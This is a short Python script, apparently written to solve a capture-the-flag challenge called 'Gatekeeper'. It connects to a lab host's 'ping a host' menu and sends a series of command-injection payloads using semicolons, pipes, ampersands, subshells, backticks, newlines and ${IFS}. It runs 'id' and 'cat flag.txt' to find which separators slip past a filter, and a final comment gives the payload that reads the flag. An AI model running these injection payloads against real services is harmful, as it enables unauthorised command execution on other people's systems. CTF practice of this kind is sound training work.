#!/usr/bin/env python3
# Gatekeeper (UNIT7000) - command-injection filter mapper.
# Drives the one-shot menu, sends one host payload per connection, classifies result.
import socket, time

HOST, PORT = "172.30.0.2", 1337

def probe(host_payload, settle=1.2):
    s = socket.create_connection((HOST, PORT), timeout=6)
    s.settimeout(2.5)
    def drain():
        out = b""
        try:
            while True:
                c = s.recv(4096)
                if not c:
                    break
                out += c
        except socket.timeout:
            pass
        return out.decode(errors="replace")
    try:
        drain()                 # banner + menu
        s.sendall(b"1\n")       # choose "ping a host"
        time.sleep(0.3); drain()
        s.sendall(host_payload.encode() + b"\n")
        time.sleep(settle)
        return drain()
    finally:
        s.close()

tests = [
    ("baseline", "127.0.0.1"),
    ("semicolon","127.0.0.1;id"),
    ("pipe",     "127.0.0.1|id"),
    ("amp",      "127.0.0.1&id"),
    ("and",      "127.0.0.1&&id"),
    ("subshell", "127.0.0.1$(id)"),
    ("backtick", "127.0.0.1`id`"),
    ("newline",  "127.0.0.1\nid"),
    ("ifs",      "127.0.0.1|cat${IFS}flag.txt"),
]

if __name__ == "__main__":
    for name, p in tests:
        try:
            out = probe(p)
        except Exception as e:
            out = "<err %s>" % e
        blocked = "Blocked by the gatekeeper" in out
        hit = "uid=" in out or "U7{" in out
        tag = "HIT " if hit else ("BLK " if blocked else "    ")
        first = " | ".join(l for l in out.splitlines() if l.strip())[:160]
        print("[%s] %-10s -> %r" % (tag, name, first))

# Flag read (manual) at the host: prompt ->  127.0.0.1|cat flag.txt
